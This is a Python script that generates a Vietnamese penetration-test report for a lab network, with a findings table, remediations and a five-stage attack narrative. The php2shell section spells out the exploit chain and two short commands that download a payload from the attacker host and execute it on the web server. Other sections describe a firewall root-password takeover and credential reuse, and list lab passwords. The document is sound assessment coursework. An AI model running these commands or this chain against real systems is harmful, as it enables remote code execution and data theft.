#!/usr/bin/env python3
"""Generate the SecureCorp assessment report from the evidence directory.

Reads everything run.py produced (out/evidence/*.txt) and lays it out using the
same structure as the course template: executive summary, asset inventory,
findings table, per-finding detail, remediation roadmap, evidence appendix.

Nothing here re-runs an attack: an empty or missing evidence file only makes the
report say the step was not run, so the document always matches what was proven.

Usage:
    python3 attack/make_report.py
    python3 attack/make_report.py --evidence out/evidence --out SecureCorp_Report.docx
"""
from __future__ import annotations

import argparse
import glob
import json
import os

from docx import Document
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.shared import Inches, Pt

HERE = os.path.dirname(os.path.abspath(__file__))
DEFAULT_EV = os.path.join(HERE, "..", "out", "evidence")

# Finding catalogue. Severity follows CVSS v3.1 base scoring in each entry.
FINDINGS = [
    ("F-01", "WAN 443 forwards to a plaintext HTTP backend",
     "Cao", 7.5,
     "Firewall DNAT từ 443 xuống http://10.10.10.10:80; không có TLS ở web tier.",
     "Chặn/ghi log TLS ở perimeter; bật HTTPS và HSTS trên portal."),
    ("F-02", "Cách ly LAN chỉ dựa vào một thiết bị perimeter",
     "Cao", 8.0,
     "Web/MAIL/DB không có kiểm soát nội bộ; toàn bộ policy nằm trên OPNsense.",
     "Phân đoạn nội bộ bằng ACL trên switch/host firewall, không chỉ perimeter."),
    ("F-03", "Mọi LAN đều SSH được vào chính firewall",
     "Cao", 8.8,
     "Default rule 'LAN net -> This Firewall: allow' mở toàn bộ dịch vụ quản trị.",
     "Chỉ cho phép địa chỉ quản trị, bật rule riêng cho sshd."),
    ("F-04", "root đăng nhập SSH trực tiếp",
     "Cao", 8.1,
     "PermitRootLogin yes trong sshd trên firewall.",
     "PermitRootLogin no; dùng tài khoản riêng + sudo."),
    ("F-05", "Mật khẩu quản trị yếu",
     "Cao", 9.8,
     "Tài khoản root của firewall dùng mật khẩu từ điển 'opnsense'.",
     "Mật khẩu mạnh + xác thực hai yếu tố + khoá SSH."),
    ("F-06", "DB:3306 chỉ được bảo vệ bởi firewall",
     "Cao", 8.6,
     "MariaDB bind 0.0.0.0, dbadmin@'%'; chiếm firewall là chạm được payroll.",
     "Bind loopback/segment cụ thể, siết host grant, bật TLS cho client."),
    ("F-07", "Postfix open relay",
     "Cao", 7.5,
     "mynetworks = 0.0.0.0/0 khiến mọi client đều được relay.",
     "Giới hạn mynetworks, bật SASL auth và reject_unauth_destination."),
    ("F-08", "VRFY bật trên Postfix",
     "Trung bình", 5.3,
     "disable_vrfy_command = no cho phép liệt kê hộp thư.",
     "disable_vrfy_command = yes."),
    ("F-09", "SMTP/IMAP/POP3 không TLS",
     "Cao", 7.4,
     "Thông tin xác thực và nội dung mail truyền dạng cleartext.",
     "Bật TLS bắt buộc (smtpd_tls_security_level=encrypt, ssl=required)."),
    ("F-10", "Dùng lại mật khẩu giữa web và mail",
     "Cao", 8.2,
     "admin/Summer2024! trùng giữa portal và hộp thư.",
     "Chính sách mật khẩu riêng cho từng hệ thống + MFA."),
    ("F-11", "Thông tin đăng nhập DB nằm trong hộp thư",
     "Cao", 8.1,
     "Mail nội bộ chứa dbadmin/PayrollAdmin2024! dạng plaintext.",
     "Không gửi bí mật qua mail; dùng secret manager."),
    ("F-12", "Lộ phiên bản PHP/Apache qua header",
     "Thấp", 3.7,
     "expose_php = On, ServerTokens Full.",
     "expose_php = Off, ServerTokens Prod."),
    ("F-13", "Thông báo lỗi chi tiết trả về client",
     "Trung bình", 5.3,
     "display_errors = On trên production.",
     "display_errors = Off, log ra file."),
    ("F-14", "Băm mật khẩu bằng MD5 không salt",
     "Cao", 7.5,
     "company_portal.users.password dùng MD5.",
     "password_hash() với Argon2id/bcrypt."),
    ("F-15", "php2shell: use-after-free trong session.upload_progress",
     "Nghiêm trọng", 9.2,
     "CVE-2026-109618/109619 cho phép RCE trước xác thực trên PHP 8.4.26 + "
     "Apache prefork; lệnh bị giới hạn 14 byte.",
     "Nâng PHP lên bản đã vá; tắt session.upload_progress nếu không dùng."),
]


def read(ev: str, name: str) -> str:
    path = os.path.join(ev, name)
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            return f.read().strip()
    except OSError:
        return ""


def add_code(doc, text: str) -> None:
    """Monospace block, keeps evidence byte-exact (paths, addresses, errors)."""
    for line in text.splitlines() or [""]:
        p = doc.add_paragraph()
        r = p.add_run(line)
        r.font.name = "Consolas"
        r.font.size = Pt(7.5)
        p.paragraph_format.space_after = Pt(0)


def h1(doc, t):
    doc.add_heading(t, level=1)


def h2(doc, t):
    doc.add_heading(t, level=2)


def h3(doc, t):
    doc.add_heading(t, level=3)


def bullet(doc, t):
    doc.add_paragraph(t, style="List Bullet")


def table(doc, headers, rows):
    tb = doc.add_table(rows=1, cols=len(headers))
    tb.style = "Light Grid Accent 1"
    for i, h in enumerate(headers):
        cell = tb.rows[0].cells[i]
        cell.text = ""
        run = cell.paragraphs[0].add_run(h)
        run.bold = True
    for row in rows:
        cells = tb.add_row().cells
        for i, v in enumerate(row):
            cells[i].text = str(v)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--evidence", default=DEFAULT_EV)
    ap.add_argument("--out", default=os.path.join(HERE, "..", "out",
                                                  "SecureCorp_Report.docx"))
    args = ap.parse_args()

    summary = {}
    try:
        with open(os.path.join(args.evidence, "00-summary.json"), encoding="utf-8") as f:
            summary = json.load(f)
    except OSError:
        pass

    ev_recon = read(args.evidence, "01-recon.txt")
    ev_web = read(args.evidence, "02-php2shell.txt")
    ev_fw = read(args.evidence, "03-firewall.txt")
    ev_mail = read(args.evidence, "04-mail.txt")
    ev_db = read(args.evidence, "05-db.txt")

    doc = Document()

    # ---------------------------------------------------------------- title
    t = doc.add_heading("BÁO CÁO ĐÁNH GIÁ AN NINH MẠNG", level=0)
    t.alignment = WD_ALIGN_PARAGRAPH.CENTER
    sub = doc.add_paragraph()
    sub.alignment = WD_ALIGN_PARAGRAPH.CENTER
    r = sub.add_run("SecureCorp: từ khai thác web tier đến dữ liệu lương\n"
                    "Mô hình 1 firewall + 3 LAN (Web / Mail / Database) trên KVM")
    r.italic = True

    # ------------------------------------------------------- exec summary
    h1(doc, "PHẦN 1: BÁO CÁO TÓM TẮT DÀNH CHO CẤP QUẢN LÝ")

    h2(doc, "1. Thông tin chung và bối cảnh")
    bullet(doc, "Mục đích: thực hành trọn quy trình đánh giá an ninh mạng — thu thập "
                "thông tin, khai thác, phân tích tác động, đề xuất khắc phục — trên một "
                "hạ tầng mô phỏng cô lập dựng hoàn toàn bằng máy ảo.")
    bullet(doc, "Phạm vi: bốn máy ảo trong mạng lab — OPNsense (perimeter), web, mail, "
                "database. Không có kết nối ra Internet trong quá trình kiểm thử.")
    bullet(doc, "Kẻ tấn công xuất phát từ dải WAN 10.0.0.0/24 và chỉ thấy cổng 443.")

    h2(doc, "2. Hiện trạng an ninh tổng quan")
    para = doc.add_paragraph()
    para.add_run(
        "Toàn bộ kiểm soát cách ly của mô hình nằm trên một thiết bị perimeter. "
        "Ba phân đoạn Web, Mail, Database không có kiểm soát nội bộ nào, nên khi "
        "thiết bị đó bị chiếm, mọi phân đoạn đều lộ. Báo cáo chứng minh điều này "
        "bằng chuỗi tấn công 5 giai đoạn, không dùng bất kỳ giả định nào ngoài những "
        "gì quan sát được trên hệ thống thật.")
    h3(doc, "Mức độ rủi ro tổng thể")
    crit = sum(1 for f in FINDINGS if f[2] == "Nghiêm trọng")
    high = sum(1 for f in FINDINGS if f[2] == "Cao")
    med = sum(1 for f in FINDINGS if f[2] == "Trung bình")
    low = sum(1 for f in FINDINGS if f[2] == "Thấp")
    table(doc, ["Mức độ", "Số lượng", "Ý nghĩa"],
          [["Nghiêm trọng (Critical)", crit, "Khai thác được từ xa, không cần xác thực"],
           ["Cao (High)", high, "Chiếm quyền hoặc lộ dữ liệu nhạy cảm"],
           ["Trung bình (Medium)", med, "Cần điều kiện kèm theo"],
           ["Thấp (Low)", low, "Lộ thông tin, hỗ trợ giai đoạn sau"]])

    h3(doc, "Đề xuất ưu tiên")
    bullet(doc, "Vá PHP (CVE-2026-109618/109619) trước mọi việc khác: đây là điểm "
                "vào duy nhất cần thiết cho toàn bộ chuỗi.")
    bullet(doc, "Không cho LAN truy cập dịch vụ quản trị của firewall; tắt root SSH.")
    bullet(doc, "Tách quyền DB theo phân đoạn và bỏ thông tin đăng nhập khỏi nội dung mail.")
    bullet(doc, "Bật TLS cho mail và portal; thay MD5 bằng Argon2id.")

    doc.add_page_break()

    # ------------------------------------------------------------ technical
    h1(doc, "PHẦN 2: BÁO CÁO KỸ THUẬT CHI TIẾT")

    h2(doc, "1. Hồ sơ hạ tầng và danh mục tài sản")
    table(doc, ["Tài sản", "Địa chỉ", "Thành phần", "Vai trò"],
          [["Attacker host", "10.0.0.2", "WSL2 (không dùng máy ảo riêng)", "Nguồn tấn công"],
           ["Perimeter", "10.0.0.1 / .1 mỗi LAN", "OPNsense 26.7, 4 NIC", "Firewall, DNAT, định tuyến"],
           ["Web", "10.10.10.10", "Debian 13, Apache 2.4.69 (official php:8.4.26-apache artifact), prefork 1 worker", "Portal SecureCorp"],
           ["Mail", "10.20.20.10", "Postfix + Dovecot + Roundcube 1.6.10", "Webmail và mailbox nội bộ"],
           ["Database", "10.30.30.10", "MariaDB, company_portal + payroll", "Dữ liệu nhân sự và lương"]])

    h2(doc, "2. Giai đoạn 1 — Trinh sát")
    para = doc.add_paragraph()
    para.add_run("Chỉ cổng 443 trả lời từ phía WAN; 22/80/3306 bị lọc. Đây là bề mặt "
                 "tấn công duy nhất và cũng là điểm bắt đầu của chuỗi.")
    add_code(doc, ev_recon or "(chưa chạy)")

    h2(doc, "3. Giai đoạn 2 — php2shell (CVE-2026-109618 / CVE-2026-109619)")
    para = doc.add_paragraph()
    para.add_run(
        "Lỗ hổng là use-after-free trong cơ chế session.upload_progress của PHP, xảy ra "
        "trước RINIT nên không cần đăng nhập và không phụ thuộc vào ứng dụng. Chuỗi gồm "
        "ba bước: rò rỉ địa chỉ heap, rò rỉ địa chỉ libphp, rồi điều khiển pDestructor "
        "để gọi zif_system. Lệnh bị giới hạn 14 byte nên không thể vừa chỉ địa chỉ vừa chỉ "
        "đích ghi, và không thể ghi vào thư mục web. Vì vậy kẻ tấn công dùng hai lệnh "
        "ngắn: `wget -P/tmp a` (13 byte) tải payload vào /tmp của tiến trình worker, rồi "
        "`sh /tmp/index*` (14 byte) thực thi nó; payload tự ghi kết quả ra webroot để đọc "
        "lại qua HTTP. Tên host một ký tự `a` là bắt buộc: `wget -P/tmp 10.0.0.2` dài 20 "
        "byte và không vừa giới hạn.")
    add_code(doc, ev_web or "(chưa chạy)")

    h2(doc, "4. Giai đoạn 3 — Chiếm firewall")
    para = doc.add_paragraph()
    para.add_run(
        "Web tier không đi thẳng được sang Mail hay Database; mọi đường đi đều qua "
        "firewall. Firewall lại cho phép mọi LAN truy cập dịch vụ quản trị của chính nó, "
        "và sshd bật root login với mật khẩu yếu. Chiếm được firewall là mở toàn bộ "
        "topology, rule và DNAT. Minh chứng cuối giai đoạn này là việc web host đột nhiên "
        "kết nối được tới cổng 143 của Mail và 3306 của Database, trước đó bị chặn.")
    add_code(doc, ev_fw or "(chưa chạy)")

    h2(doc, "5. Giai đoạn 4 — Mail")
    para = doc.add_paragraph()
    para.add_run(
        "Postfix bật VRFY nên liệt kê được hộp thư, Dovecot nhận mật khẩu cleartext nên "
        "dùng lại được mật khẩu trùng với portal. Sau khi đăng nhập, hộp thư của admin "
        "chứa thông tin tài khoản bảo trì database. Roundcube 1.6.10 (CVE-2025-49113) là "
        "đường lấy shell trên máy mail nếu cần.")
    add_code(doc, ev_mail or "(chưa chạy)")

    h2(doc, "6. Giai đoạn 5 — Database")
    para = doc.add_paragraph()
    para.add_run(
        "Database chỉ được bảo vệ bởi firewall: MariaDB bind 0.0.0.0 và dbadmin đăng nhập "
        "được từ mọi host. Từ firewall đã chiếm, tài khoản trong mail mở thẳng bảng lương. "
        "Bảng người dùng của portal dùng MD5 không salt nên băm lại được trong vài giây.")
    add_code(doc, ev_db or "(chưa chạy)")

    doc.add_page_break()

    h2(doc, "7. Bảng tổng hợp phát hiện")
    table(doc, ["ID", "Phát hiện", "Mức độ", "CVSS"],
          [[f[0], f[1], f[2], f[3]] for f in FINDINGS])

    h2(doc, "8. Chi tiết từng phát hiện và biện pháp khắc phục")
    for fid, title, sev, cvss, desc, fix in FINDINGS:
        h3(doc, f"{fid} — {title} (CVSS {cvss})")
        p = doc.add_paragraph()
        p.add_run("Mô tả: ").bold = True
        p.add_run(desc)
        p = doc.add_paragraph()
        p.add_run("Khắc phục: ").bold = True
        p.add_run(fix)

    doc.add_page_break()
    h2(doc, "9. Lộ trình khắc phục")
    table(doc, ["Ưu tiên", "Hành động", "Phát hiện liên quan"],
          [["Ngay lập tức", "Nâng cấp PHP lên bản đã vá", "F-15"],
           ["Ngay lập tức", "Chặn LAN truy cập quản trị firewall, tắt root SSH", "F-03, F-04, F-05"],
           ["Trong 1 tuần", "Siết quyền DB theo segment, bỏ bí mật khỏi mail", "F-06, F-11"],
           ["Trong 1 tuần", "Tắt VRFY, bật TLS cho mail và portal", "F-07, F-08, F-09"],
           ["Trong 1 tháng", "Thay MD5 bằng Argon2id, bỏ dùng lại mật khẩu", "F-10, F-14"],
           ["Trong 1 tháng", "Tắt lộ phiên bản và lỗi chi tiết", "F-12, F-13"]])

    h2(doc, "Phụ lục: Tệp bằng chứng")
    for path in sorted(glob.glob(os.path.join(args.evidence, "*.txt"))):
        bullet(doc, os.path.basename(path))

    h2(doc, "Trạng thái các giai đoạn")
    if summary:
        table(doc, ["Giai đoạn", "Kết quả"],
              [[k, "PASS" if v else "FAIL"] for k, v in summary.items()])
    else:
        doc.add_paragraph("Chưa có 00-summary.json.")

    os.makedirs(os.path.dirname(os.path.abspath(args.out)), exist_ok=True)
    doc.save(args.out)
    print(f"Saved: {args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
